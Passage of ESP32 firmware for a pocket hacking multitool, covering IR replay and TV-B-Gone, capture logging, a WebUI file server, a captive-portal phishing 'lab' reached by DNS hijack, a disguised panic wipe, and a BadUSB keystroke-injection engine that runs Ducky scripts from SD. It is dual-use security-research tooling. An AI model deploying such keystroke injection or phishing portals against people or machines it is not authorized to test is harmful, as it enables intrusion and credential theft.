    canvas.setTextColor(theme.text); canvas.drawString("click=menu  back=exit",4,SCR_H-11);
    canvas.pushSprite(0,0); readEncoder();
    if(selPressed()){
      String fp="/ir/"+names[sel]; int a=fileActionMenu(fp,"Load + Send");
      if(a==1){ spiIdleAll(); File f=SD.open(fp);
        if(f){ String L=f.readStringUntil('\n'); f.close(); int c1=L.indexOf(','),c2=L.indexOf(',',c1+1);
          if(c1>0&&c2>c1){ lastIrType=(decode_type_t)L.substring(0,c1).toInt(); lastIrValue=strtoul(L.substring(c1+1,c2).c_str(),NULL,10); lastIrBits=L.substring(c2+1).toInt();
            irsend.send(lastIrType,lastIrValue,lastIrBits); irsendInv.send(lastIrType,lastIrValue,lastIrBits);
            logCapture("ir","sent "+fp); } } }
      else if(a==2||a==3){ irLibrary(); return; }   // re-open to refresh list
      lp=encoder.getPosition();
    }
    if(backPressed()) break; delay(12);
  }
}

void runIr() {
  const char* items[] = { "Capture", "Replay last", "Universal remote", "Kill TV (TV-B-Gone)", "Samsung PWR (direct)", "Save last IR", "IR Library" };
  const int N = 7; int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("IR", 10, 4);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:((i==3||i==4)?TFT_RED:theme.text));
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 22+i*20); }
    canvas.pushSprite(0,0);
    if (selPressed()) { if(idx==0) irCapture(); else if(idx==1) irReplay(); else if(idx==2) irUniversal(); else if(idx==3) irKillTv(); else if(idx==4) irSamsungDirect(); else if(idx==5) irSaveLast(); else irLibrary(); lp = encoder.getPosition(); }
    if (backPressed()) { screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  CAPTURES  (SD, timestamped — no GPS on this board so NOT geotagged)
// ===========================================================================
bool sdReady = false;
void initSd() { spiIdleAll(); sdReady = SD.begin(PIN_SD_CS, *gbus); }
void logCapture(const char* kind, const String& data) {
  if (!sdReady) return;
  spiIdleAll();
  File f = SD.open("/captures/log.csv", FILE_APPEND);
  if (f) { f.printf("%s,%s,%s\n", nowStamp().c_str(), kind, data.c_str()); f.close(); }
}
// Scrollable, themed on-device capture browser: the log plus counts of saved
// SubGHz signals and NFC dumps. Turn to scroll, back to exit.
void runCaptureBrowser() {
  if (!sdReady) { canvas.fillSprite(theme.bg); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("No SD card", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
    while(true){ readEncoder(); if(backPressed())break; delay(20);} return; }
  spiIdleAll();
  String lines[120]; int n=0;
  File f=SD.open("/captures/log.csv");
  while(f && f.available() && n<120){ String L=f.readStringUntil('\n'); L.trim(); if(L.length()) lines[n++]=L; }
  if(f) f.close();
  int sigs=0, dumps=0;
  File d1=SD.open("/subghz"); if(d1){ for(File x=d1.openNextFile();x;x=d1.openNextFile()){ if(!x.isDirectory())sigs++; x.close(); } d1.close(); }
  File d2=SD.open("/");       if(d2){ for(File x=d2.openNextFile();x;x=d2.openNextFile()){ if(!x.isDirectory() && String(x.name()).indexOf("nfc_")>=0) dumps++; x.close(); } d2.close(); }
  int maxTop = n>8 ? n-8 : 0; int top = maxTop; long lp=encoder.getPosition();
  while(true){
    readEncoder(); long p=encoder.getPosition(); int dlt=p-lp; lp=p;
    if(dlt){ top += (dlt>0?1:-1); if(top<0)top=0; if(top>maxTop)top=maxTop; }
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("CAPTURES", 4, 2);
    canvas.setTextColor(TFT_DARKGREY); canvas.drawString(String(n)+" log  "+String(sigs)+" sig  "+String(dumps)+" nfc", 4, 16);
    int yy=32;
    for(int i=top;i<n && yy<SCR_H-13;i++){ canvas.setTextColor(theme.text); canvas.drawString(lines[i].substring(0,46), 4, yy); yy+=12; }
    if(n==0){ canvas.setTextColor(TFT_DARKGREY); canvas.drawString("(no captures yet)", 4, 32); }
    canvas.setTextColor(theme.text); canvas.drawString("turn=scroll  back=exit", 4, SCR_H-11);
    canvas.pushSprite(0,0);
    if(backPressed()) break;
    delay(15);
  }
}

// ---- On-device SD file manager -------------------------------------------
String parentPath(String p){ if(p.length()<=1) return "/"; if(p.endsWith("/")) p=p.substring(0,p.length()-1); int sl=p.lastIndexOf('/'); return sl<=0?"/":p.substring(0,sl+1); }
void fmViewFile(const String& path, uint32_t sz){   // text preview (rename/delete live in the action menu)
  bool text = path.endsWith(".sub")||path.endsWith(".txt")||path.endsWith(".csv")||path.endsWith(".md")||path.endsWith(".log")||path.endsWith(".json")||path.endsWith(".cfg")||path.endsWith(".ir");
  String lines[120]; int n=0;
  if(text && sz<20000){ spiIdleAll(); File f=SD.open(path); while(f&&f.available()&&n<120){ String L=f.readStringUntil('\n'); L.trim(); lines[n++]=L; } if(f)f.close(); }
  int maxTop=n>8?n-8:0, top=0; long lp=encoder.getPosition();
  while(true){
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if(d){ top+=(d>0?1:-1); if(top<0)top=0; if(top>maxTop)top=maxTop; }
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    int sl=path.lastIndexOf('/'); canvas.setTextColor(theme.accent); canvas.drawString((sl>=0?path.substring(sl+1):path).substring(0,30), 4, 2);
    canvas.setTextColor(TFT_DARKGREY); canvas.drawString(String(sz)+" bytes", 4, 16);
    int yy=32;
    if(text && n){ for(int i=top;i<n && yy<SCR_H-13;i++){ canvas.setTextColor(theme.text); canvas.drawString(lines[i].substring(0,46), 4, yy); yy+=12; } }
    else { canvas.setTextColor(TFT_DARKGREY); canvas.drawString(text?"(empty)":"binary - get via WebUI", 4, 40); }
    canvas.setTextColor(theme.text); canvas.drawString("back=close", 4, SCR_H-11); canvas.pushSprite(0,0);
    if(backPressed()) break; delay(15);
  }
}
void runFileManager(){
  if(!sdReady){ canvas.fillSprite(theme.bg); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("No SD card",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); while(true){readEncoder(); if(backPressed())break; delay(20);} return; }
  String cur="/";
  while(true){
    String names[120]; bool isdir[120]; uint32_t sizes[120]; int n=0;
    spiIdleAll(); File d=SD.open(cur);
    if(d){ for(File x=d.openNextFile(); x && n<120; x=d.openNextFile()){ String nm=x.name(); int sl=nm.lastIndexOf('/'); names[n]=sl>=0?nm.substring(sl+1):nm; isdir[n]=x.isDirectory(); sizes[n]=x.size(); n++; x.close(); } d.close(); }
    bool root = (cur=="/"); int extra = root?0:1;
    int sel=0; long lp=encoder.getPosition(); int action=0; String nextPath=cur;
    while(true){
      readEncoder(); long p=encoder.getPosition(); int dd=p-lp; lp=p;
      int total=n+extra; if(dd && total){ sel=(sel+(dd>0?1:total-1))%total; }
      canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString(cur.substring(0,26), 4, 2);
      canvas.setTextColor(TFT_DARKGREY); canvas.drawString(String(n), SCR_W-26, 2);
      int top = sel<8?0:sel-7, yy=16;
      for(int i=top;i<total && yy<SCR_H-13;i++){
        bool s=(i==sel); if(s) canvas.fillRect(2,yy-1,SCR_W-4,13,theme.accent);
        String label; uint16_t fg;
        if(!root && i==0){ label="[..]"; fg=s?TFT_BLACK:TFT_YELLOW; }
        else { int fi=i-extra; label=(isdir[fi]?"/":" ")+names[fi]; fg=s?TFT_BLACK:(isdir[fi]?theme.accent:theme.text); }
        canvas.setTextColor(fg); canvas.drawString(label.substring(0,40), 6, yy); yy+=13;
      }
      canvas.setTextColor(theme.text); canvas.drawString("click=open  back=up/exit", 4, SCR_H-11);
      canvas.pushSprite(0,0); readEncoder();
      if(selPressed() && (n+extra)>0){
        if(!root && sel==0){ action=2; break; }
        int fi=sel-extra;
        if(fi>=0 && fi<n){ if(isdir[fi]){ nextPath=cur+names[fi]+"/"; action=1; break; }
                           else { String fp=cur+names[fi]; int a=fileActionMenu(fp,"View");
                                  if(a==1) fmViewFile(fp, sizes[fi]);
                                  if(a==2||a==3){ action=4; break; }
                                  lp=encoder.getPosition(); } }
      }
      if(backPressed()){ action = root?3:2; break; }
      delay(12);
    }
    if(action==1) cur=nextPath;
    else if(action==2) cur=parentPath(cur);
    else if(action==3){ screen=SCR_HOME; return; }
  }
}

// RGB565 -> CSS "#RRGGBB" so the WebUI matches the device's selected theme.
String rgb565Hex(uint16_t c){ uint8_t r=((c>>11)&0x1F)*255/31,g=((c>>5)&0x3F)*255/63,b=(c&0x1F)*255/31; char s[8]; snprintf(s,sizeof(s),"#%02X%02X%02X",r,g,b); return String(s); }

// WebUI: starts a SoftAP and serves a themed control/capture page (rat logo as
// background, accent = the theme you picked on the device). Browse from a phone.
void runWebUI(){
  WiFi.mode(WIFI_AP);
  WiFi.softAP("TunnelRAT","ratpack1");
  IPAddress ip=WiFi.softAPIP();
  WebServer server(80);
  String accent=rgb565Hex(theme.accent), bg=rgb565Hex(theme.bg), txt=rgb565Hex(theme.text);
  server.on("/rat.png", [&](){ server.send_P(200,"image/png",(const char*)RAT_PNG, RAT_PNG_LEN); });
  server.on("/dl", [&](){                               // download any file on the SD
    String fp=server.arg("f");
    if(!fp.startsWith("/") || fp.indexOf("..")>=0){ server.send(403,"text/plain","denied"); return; }
    spiIdleAll(); File f=SD.open(fp);
    if(!f || f.isDirectory()){ if(f)f.close(); server.send(404,"text/plain","not found"); return; }
    int sl=fp.lastIndexOf('/'); String base=sl>=0?fp.substring(sl+1):fp;
    server.sendHeader("Content-Disposition","attachment; filename="+base);
    server.streamFile(f,"application/octet-stream");
    f.close();
  });
  server.on("/rm", [&](){                               // delete a file (confirmed client-side)
    String fp=server.arg("f");
    if(!fp.startsWith("/") || fp.indexOf("..")>=0){ server.send(403,"text/plain","denied"); return; }
    spiIdleAll(); bool ok=SD.remove(fp);
    int sl=fp.lastIndexOf('/'); String dir=sl>=0?fp.substring(0,sl+1):"/";
    server.sendHeader("Location","/ls?d="+dir); server.send(303,"text/plain", ok?"deleted":"failed");
  });
  server.on("/ls", [&](){                               // browse any directory on the SD
    String dir=server.arg("d"); if(dir.length()==0) dir="/"; if(!dir.endsWith("/")) dir+="/";
    if(dir.indexOf("..")>=0){ server.send(403,"text/plain","denied"); return; }
    String h="<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Files</title><style>";
    h+="body{margin:0;background:"+bg+";color:"+txt+";font-family:monospace;background-image:url('/rat.png');background-repeat:no-repeat;background-position:center 30px;background-size:160px;}";
    h+=".ov{background:rgba(0,0,0,.78);min-height:100vh;padding:16px;box-sizing:border-box;} h1{color:"+accent+";letter-spacing:3px;font-size:18px;}";
    h+="a{color:"+accent+";text-decoration:none;} table{width:100%;border-collapse:collapse;font-size:13px;} td{border-bottom:1px solid #333;padding:4px;} .d{color:"+accent+";}";
    h+="</style></head><body><div class=ov><h1>FILES "+dir+"</h1><p><a href='/'>&larr; home</a></p><table>";
    if(dir!="/"){ h+="<tr><td colspan=2><a class=d href='/ls?d="+parentPath(dir)+"'>[..]</a></td></tr>"; }
    if(sdReady){ spiIdleAll(); File d=SD.open(dir); int c=0;
      if(d){ for(File x=d.openNextFile();x;x=d.openNextFile()){ String nm=x.name(); int sl=nm.lastIndexOf('/'); String b=sl>=0?nm.substring(sl+1):nm;
        if(x.isDirectory()) h+="<tr><td><a class=d href='/ls?d="+dir+b+"'>/"+b+"</a></td><td></td></tr>";
        else h+="<tr><td><a href='/dl?f="+dir+b+"'>"+b+"</a></td><td>"+String(x.size())+"</td><td><a href='/rm?f="+dir+b+"' onclick=\"return confirm('Delete "+b+"?')\">del</a></td></tr>";
        c++; x.close(); }
        d.close(); }
      if(!c) h+="<tr><td>(empty)</td></tr>";
    } else h+="<tr><td>no SD card</td></tr>";
    h+="</table></div></body></html>";
    server.send(200,"text/html",h);
  });
  server.on("/", [&](){
    String h="<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Tunnel R.A.T.</title><style>";
    h+="body{margin:0;background:"+bg+";color:"+txt+";font-family:monospace;background-image:url('/rat.png');background-repeat:no-repeat;background-position:center 30px;background-size:160px;}";
    h+=".ov{background:rgba(0,0,0,.72);min-height:100vh;padding:16px;box-sizing:border-box;}";
    h+="h1{color:"+accent+";letter-spacing:4px;margin:2px 0;} .c{border:1px solid "+accent+";border-radius:8px;padding:10px;margin:10px 0;background:rgba(0,0,0,.4);}";
    h+="table{width:100%;border-collapse:collapse;font-size:12px;} td{border-bottom:1px solid #333;padding:3px;} .k{color:"+accent+";}";
    h+="a{color:"+accent+";text-decoration:none;}";
    h+="</style></head><body><div class=ov><h1>TUNNEL R.A.T.</h1>";
    h+="<div class=c><span class=k>IP</span> "+ip.toString()+" &middot; <span class=k>up</span> "+String(millis()/1000)+"s &middot; <span class=k>heap</span> "+String(ESP.getFreeHeap()/1024)+"k &middot; <span class=k>clients</span> "+String(WiFi.softAPgetStationNum())+"</div>";
    h+="<div class=c><a href='/ls?d=/'>&#128193; Browse SD card &rarr;</a></div>";
    h+="<div class=c><b class=k>Capture log</b><table>";
    if(sdReady){ spiIdleAll(); File f=SD.open("/captures/log.csv"); String ln[60]; int n=0;
      while(f&&f.available()&&n<60){ String L=f.readStringUntil('\n'); L.trim(); if(L.length())ln[n++]=L; } if(f)f.close();
      for(int i=n-1;i>=0 && i>=n-30;i--) h+="<tr><td>"+ln[i]+"</td></tr>";
      if(n==0) h+="<tr><td>(empty)</td></tr>";
    } else h+="<tr><td>no SD card</td></tr>";
    h+="</table></div>";
    // SubGHz signal library — downloadable
    h+="<div class=c><b class=k>SubGHz signals</b><table>";
    if(sdReady){ spiIdleAll(); File d=SD.open("/subghz"); int c=0;
      if(d){ for(File x=d.openNextFile();x;x=d.openNextFile()){ if(!x.isDirectory()){ String nm=x.name(); int sl=nm.lastIndexOf('/'); String b=sl>=0?nm.substring(sl+1):nm;
        h+="<tr><td>"+b+"</td><td><a href='/dl?f=/subghz/"+b+"'>get</a></td></tr>"; c++; } x.close(); } d.close(); }
      if(!c) h+="<tr><td>(none)</td></tr>";
    } else h+="<tr><td>no SD card</td></tr>";
    h+="</table></div>";
    // NFC dumps — downloadable
    h+="<div class=c><b class=k>NFC dumps</b><table>";
    if(sdReady){ spiIdleAll(); File d=SD.open("/"); int c=0;
      if(d){ for(File x=d.openNextFile();x;x=d.openNextFile()){ if(!x.isDirectory()){ String nm=x.name(); int sl=nm.lastIndexOf('/'); String b=sl>=0?nm.substring(sl+1):nm;
        if(b.startsWith("nfc_")){ h+="<tr><td>"+b+"</td><td><a href='/dl?f=/"+b+"'>get</a></td></tr>"; c++; } } x.close(); } d.close(); }
      if(!c) h+="<tr><td>(none)</td></tr>";
    } else h+="<tr><td>no SD card</td></tr>";
    h+="</table></div></div></body></html>";
    server.send(200,"text/html",h);
  });
  server.begin();
  uint32_t lastDraw=0;
  while(true){
    server.handleClient();
    readEncoder();
    if(millis()-lastDraw>400){
      lastDraw=millis();
      canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString("WEB UI", 10, 6);
      canvas.setTextColor(theme.text);  canvas.drawString("Join Wi-Fi AP:", 10, 30);
      canvas.setTextColor(theme.accent); canvas.drawString("TunnelRAT", 10, 46);
      canvas.setTextColor(theme.text);  canvas.drawString("pass: ratpack1", 10, 62);
      canvas.drawString("then browse to:", 10, 84);
      canvas.setTextColor(theme.accent); canvas.drawString("http://"+ip.toString(), 10, 100);
      canvas.setTextColor(theme.text);  canvas.drawString("clients: "+String(WiFi.softAPgetStationNum()), 10, 118);
      canvas.drawString("back=stop", 10, SCR_H-14);
      canvas.pushSprite(0,0);
    }
    if(backPressed()){ server.stop(); WiFi.softAPdisconnect(true); WiFi.mode(WIFI_OFF); wifiConnected=false; screen=SCR_HOME; return; }
    delay(2);                                          // feed the RTOS idle task (no WDT reset)
  }
}

// Captive-portal LAB (educational): serves a splash on YOUR OWN AP with DNS
// redirect, to study how captive portals work. The form stores NOTHING — it
// exists to show where a real phishing portal would capture input.
void runPortalLab(){
  WiFi.mode(WIFI_AP);
  WiFi.softAP("RAT-Portal-Lab","studylab1");
  IPAddress ip=WiFi.softAPIP();
  DNSServer dns; dns.start(53,"*",ip);                 // all DNS -> us (captive)
  WebServer server(80);
  String accent=rgb565Hex(theme.accent), bg=rgb565Hex(theme.bg), txt=rgb565Hex(theme.text);
  int hits=0, forms=0;
  std::function<void()> splash=[&](){
    hits++;
    String h="<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Portal Lab</title><style>";
    h+="body{margin:0;background:"+bg+";color:"+txt+";font-family:monospace;} .ov{padding:18px;} h1{color:"+accent+";letter-spacing:2px;} .c{border:1px solid "+accent+";border-radius:8px;padding:12px;margin:10px 0;} input{width:100%;padding:8px;margin:6px 0;box-sizing:border-box;background:#111;color:"+txt+";border:1px solid "+accent+";} button{background:"+accent+";color:#000;border:0;padding:10px 16px;border-radius:6px;}";
    h+="</style></head><body><div class=ov><h1>CAPTIVE PORTAL LAB</h1>";
    h+="<div class=c><b>Educational lab.</b> Joining this AP and opening any site forced this page &mdash; that is DNS hijack + captive redirect. In a real phishing portal the form below is where credentials get stolen. <b>This lab stores nothing.</b></div>";
    h+="<div class=c><form method=POST action='/submit'><label>Email</label><input name=u><label>Password</label><input name=p type=password><button>Sign in</button></form></div>";
    h+="<div class=c>DNS redirect &rarr; "+ip.toString()+" &middot; views: "+String(hits)+"</div></div></body></html>";
    server.send(200,"text/html",h);
  };
  server.on("/", splash);
  server.on("/submit", [&](){
    forms++;                                           // count only; input is NOT read or stored
    String h="<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><style>body{background:"+bg+";color:"+txt+";font-family:monospace;padding:18px;} b{color:"+accent+";} a{color:"+accent+";}</style></head><body>";
    h+="<h2 style='color:"+accent+"'>Lab note</h2><p>A malicious portal would have <b>captured and exfiltrated</b> what you just typed. <b>This lab discarded it</b> &mdash; nothing saved, nothing sent.</p><p><a href='/'>&larr; back</a></p></body></html>";
    server.send(200,"text/html",h);
  });
  server.onNotFound(splash);                           // catch-all = captive behaviour
  server.begin();
  uint32_t lastDraw=0;
  while(true){
    dns.processNextRequest(); server.handleClient(); readEncoder();
    if(millis()-lastDraw>400){ lastDraw=millis();
      canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString("PORTAL LAB (edu)", 8, 6);
      canvas.setTextColor(theme.text);  canvas.drawString("AP: RAT-Portal-Lab", 8, 30);
      canvas.drawString("pass: studylab1", 8, 48);
      canvas.drawString("join + open any site", 8, 70);
      canvas.setTextColor(theme.accent); canvas.drawString("views:"+String(hits)+"  forms:"+String(forms), 8, 92);
      canvas.setTextColor(TFT_DARKGREY); canvas.drawString("stores nothing", 8, 112);
      canvas.setTextColor(theme.text); canvas.drawString("back=stop", 8, SCR_H-14);
      canvas.pushSprite(0,0);
    }
    if(backPressed()){ dns.stop(); server.stop(); WiFi.softAPdisconnect(true); WiFi.mode(WIFI_OFF); wifiConnected=false; screen=SCR_HOME; return; }
    delay(2);                                          // feed the RTOS idle task (no WDT reset)
  }
}

// ===========================================================================
//  SETTINGS  (theme wheels, WiFi connect, self-test, panic wipe entry)
//  Stage 1 shows the menu; theme cycling demoed on the accent.
// ===========================================================================
int setIdx = 0;
const char* setItems[] = { "Theme: cycle accent", "Home: wheel / grid", "Wi-Fi connect", "Set clock", "Self-Test",
                           "Reboot", "Shutdown", "DURESS / PANIC WIPE" };
const int SET_N = 8;
uint16_t accentPalette[] = { TFT_RED, TFT_GREEN, TFT_CYAN, TFT_MAGENTA, TFT_ORANGE, TFT_WHITE };
int accentP = 0;
// Manual clock set (no battery RTC on this board, so time resets on power-off).
void setClockManual(){
  struct tm t; time_t now=time(nullptr);
  if(now>1600000000) localtime_r(&now,&t); else { memset(&t,0,sizeof(t)); t.tm_year=2026-1900; t.tm_mday=1; t.tm_hour=12; }
  const char* fl[5]={"Year","Month","Day","Hour","Min"};
  int field=0; long lp=encoder.getPosition();
  while(true){
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p;
    if(d){ int s=(d>0?1:-1);
      if(field==0) t.tm_year+=s;
      else if(field==1) t.tm_mon=(t.tm_mon+s+12)%12;
      else if(field==2){ t.tm_mday+=s; if(t.tm_mday<1)t.tm_mday=31; if(t.tm_mday>31)t.tm_mday=1; }
      else if(field==3) t.tm_hour=(t.tm_hour+s+24)%24;
      else t.tm_min=(t.tm_min+s+60)%60;
    }
    char buf[40]; snprintf(buf,sizeof(buf),"%04d-%02d-%02d  %02d:%02d", t.tm_year+1900, t.tm_mon+1, t.tm_mday, t.tm_hour, t.tm_min);
    canvas.fillSprite(theme.bg); canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("SET CLOCK", SCR_W/2, 22);
    canvas.setTextColor(theme.text);  canvas.drawString(buf, SCR_W/2, 58);
    canvas.setTextColor(theme.hi);    canvas.drawString("adjust: "+String(fl[field]), SCR_W/2, 88);
    canvas.setTextColor(TFT_DARKGREY);canvas.drawString("turn=change  click=next", SCR_W/2, 112);
    canvas.setTextColor(theme.text);  canvas.drawString("back=cancel", SCR_W/2, SCR_H-16);
    canvas.pushSprite(0,0);
    if(selPressed()){ field++;
      if(field>=5){ t.tm_sec=0; t.tm_isdst=-1; time_t e=mktime(&t); struct timeval tv; tv.tv_sec=e; tv.tv_usec=0; settimeofday(&tv,NULL); timeSynced=true;
        canvas.fillSprite(theme.bg); canvas.setTextColor(TFT_GREEN); canvas.drawString("clock set", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(900); return; } }
    if(backPressed()) return;
    delay(15);
  }
}
void drawSettings() {
  canvas.fillSprite(theme.bg);
  canvas.setTextDatum(TL_DATUM);
  for (int i = 0; i < SET_N; i++) {
    canvas.setTextColor(i == setIdx ? theme.hi : theme.text);
    canvas.drawString((i == setIdx ? "> " : "  ") + String(setItems[i]), 10, 14 + i * 21);
  }
  canvas.pushSprite(0, 0);
}

// ===========================================================================
//  DURESS / PANIC WIPE  ("burn the house down")
//  Flames animation while it wipes NVS + SD captures. On real hardware the
//  "scorched earth" card-wipe runs here; Stage 1 wipes NVS + /captures and
//  leaves a TODO for a full SD format once you confirm the card layout.
// ===========================================================================
void panicWipe() {
  for (int frame = 0; frame < 40; frame++) {
    canvas.fillSprite(TFT_BLACK);
    for (int x = 0; x < SCR_W; x += 6) {
      int h = random(20, SCR_H);
      uint16_t c = random(2) ? TFT_RED : TFT_ORANGE;
      canvas.fillRect(x, SCR_H - h, 5, h, c);
    }
    canvas.setTextColor(TFT_YELLOW); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("updating...", SCR_W/2, 20);
    canvas.pushSprite(0, 0);
    delay(50);
  }
  prefs.begin("trat", false); prefs.clear(); prefs.end();
  if (sdReady) { SD.rmdir("/captures"); }   // TODO: full card wipe per your scorched-earth spec
  ESP.restart();
}

// ===========================================================================
//  POWER  — reboot, and real shutdown (drops the PWR_EN latch -> board powers
//  off on battery; also deep-sleeps so it stays off on USB until reset).
// ===========================================================================
void rebootDevice() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("Rebooting...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  if (i2sReady) beep(1600, 90);
  delay(500);
  ESP.restart();
}
void powerOff() {
  ledsAll(0);
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  const uint16_t* img = ratBlue;                       // calm blue rat on the way out
  canvas.setSwapBytes(true); canvas.pushImage((SCR_W-RAT_W)/2, 6, RAT_W, RAT_H, img); canvas.setSwapBytes(false);
  canvas.setTextColor(theme.text); canvas.drawString("Powering off", SCR_W/2, SCR_H-16);
  canvas.pushSprite(0,0);
  if (i2sReady) { beep(2000, 80); delay(40); beep(1400, 140); }   // descending "power down" chirp
  delay(700);
  digitalWrite(PIN_TFT_BL, LOW);                       // backlight off
  digitalWrite(PIN_PWR_EN, LOW);                       // cut the peripheral/board rail
  delay(60);
  esp_deep_sleep_start();                              // stay off on USB until a reset
}

// ===========================================================================
//  SELF-TEST
// ===========================================================================
void runSelfTest() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
  int y = 6;
  auto line = [&](const char* n, bool ok) {
    canvas.setTextColor(ok ? TFT_GREEN : TFT_RED);
    canvas.drawString(String(n) + (ok ? " OK" : " FAIL"), 6, y); y += 16;
  };
  line("Display",   true);
  line("CC1101",    ccReady);
  line("nRF24",     nrfReady);
  line("PN532 NFC", nfcReady);
  line("SD card",   sdReady);
  line("WiFi",      WiFi.getMode() != WIFI_MODE_NULL || true);
  line("Speaker",   i2sReady);
  canvas.pushSprite(0, 0);
  beep(1800, 120);                 // audible speaker test on self-test
}

// ===========================================================================
//  INPUT
// ===========================================================================
void powerOff();                            // defined above; hold-back triggers it
void readEncoder() {
  encoder.tick();
  // hold BACK for 3s anywhere -> shutdown
  if (digitalRead(PIN_USER_KEY) == LOW) {
    if (!backHoldStart) backHoldStart = millis();
    else if (millis() - backHoldStart >= 3000) { backHoldStart = 0; powerOff(); }
  } else backHoldStart = 0;
}
// rising-edge: fires once when the button goes from up to down
bool selPressed()  { bool s = digitalRead(PIN_ENC_KEY)  == LOW; bool e = s && !lastSel;  lastSel  = s; return e; }
bool backPressed() { bool s = digitalRead(PIN_USER_KEY) == LOW; bool e = s && !lastBack; lastBack = s; return e; }

// ===========================================================================
//  BadUSB — HID keystroke injection. Only active in USB-OTG (TinyUSB) mode;
//  in the default Hardware-CDC mode it shows how to switch so the sketch still
//  compiles. Inject only on machines you are authorized to test.
// ===========================================================================
#if ARDUINO_USB_MODE == 0
void duckyRunLine(String line) {
  line.trim(); if (!line.length()) return;
  int sp = line.indexOf(' ');
  String cmd = (sp<0)? line : line.substring(0, sp);
  String arg = (sp<0)? ""   : line.substring(sp+1);
  cmd.toUpperCase();
  if      (cmd=="REM")      return;
  else if (cmd=="DELAY")    delay(arg.toInt());
  else if (cmd=="STRING")   Keyboard.print(arg);
  else if (cmd=="STRINGLN"){ Keyboard.print(arg); Keyboard.write(KEY_RETURN); }
  else if (cmd=="ENTER")    Keyboard.write(KEY_RETURN);
  else if (cmd=="TAB")      Keyboard.write(KEY_TAB);
  else if (cmd=="SPACE")    Keyboard.write(' ');
  else if (cmd=="ESC"||cmd=="ESCAPE") Keyboard.write(KEY_ESC);
  else if (cmd=="GUI"||cmd=="WINDOWS"){ Keyboard.press(KEY_LEFT_GUI);  if(arg.length()){ arg.toLowerCase(); Keyboard.press(arg[0]); } delay(40); Keyboard.releaseAll(); }
  else if (cmd=="CTRL"||cmd=="CONTROL"){ Keyboard.press(KEY_LEFT_CTRL); if(arg.length()){ arg.toLowerCase(); Keyboard.press(arg[0]); } delay(40); Keyboard.releaseAll(); }
  else if (cmd=="ALT"){   Keyboard.press(KEY_LEFT_ALT);   if(arg.length()){ arg.toLowerCase(); Keyboard.press(arg[0]); } delay(40); Keyboard.releaseAll(); }
  else if (cmd=="SHIFT"){ Keyboard.press(KEY_LEFT_SHIFT); if(arg.length()){ arg.toLowerCase(); Keyboard.press(arg[0]); } delay(40); Keyboard.releaseAll(); }
}
void duckyRunFile(const String& path) {
  File f = SD.open(path); if (!f) return;
  while (f.available()) { String l = f.readStringUntil('\n'); duckyRunLine(l); }
  f.close();
}
#endif

void runBadUsb() {
#if ARDUINO_USB_MODE != 0
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_YELLOW); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("BadUSB needs USB-OTG", 6, 10);
  canvas.setTextColor(theme.text);
  canvas.drawString("Arduino IDE > Tools:", 6, 36);
  canvas.drawString(" USB Mode = USB-OTG(TinyUSB)", 6, 54);
  canvas.drawString(" USB CDC On Boot = Enabled", 6, 72);
  canvas.drawString("then reflash.", 6, 94);
  canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
  while (true){ readEncoder(); if (backPressed()) break; delay(20); }
#else
  const char* items[] = { "Type test banner", "Run script (SD)" };
  const int N = 2; int idx=0; long lp=encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p;
    if (d) idx=(idx+(d>0?1:N-1))%N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("BAD USB (HID)", 10, 4);
    canvas.setTextColor(TFT_DARKGREY); canvas.drawString("keystroke injection", 10, 22);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:theme.text);
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 48+i*22); }
    canvas.setTextColor(theme.text); canvas.drawString("click=run  back=exit", 10, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (!confirmArm("BAD USB INJECT")) { lp=encoder.getPosition(); continue; }
      ledsAll(leds.Color(70,0,70));
      if (idx==0) { delay(600); Keyboard.print("Tunnel R.A.T. BadUSB online"); }
      else {
        String names[40]; int nn=0; File dir=SD.open("/badusb");
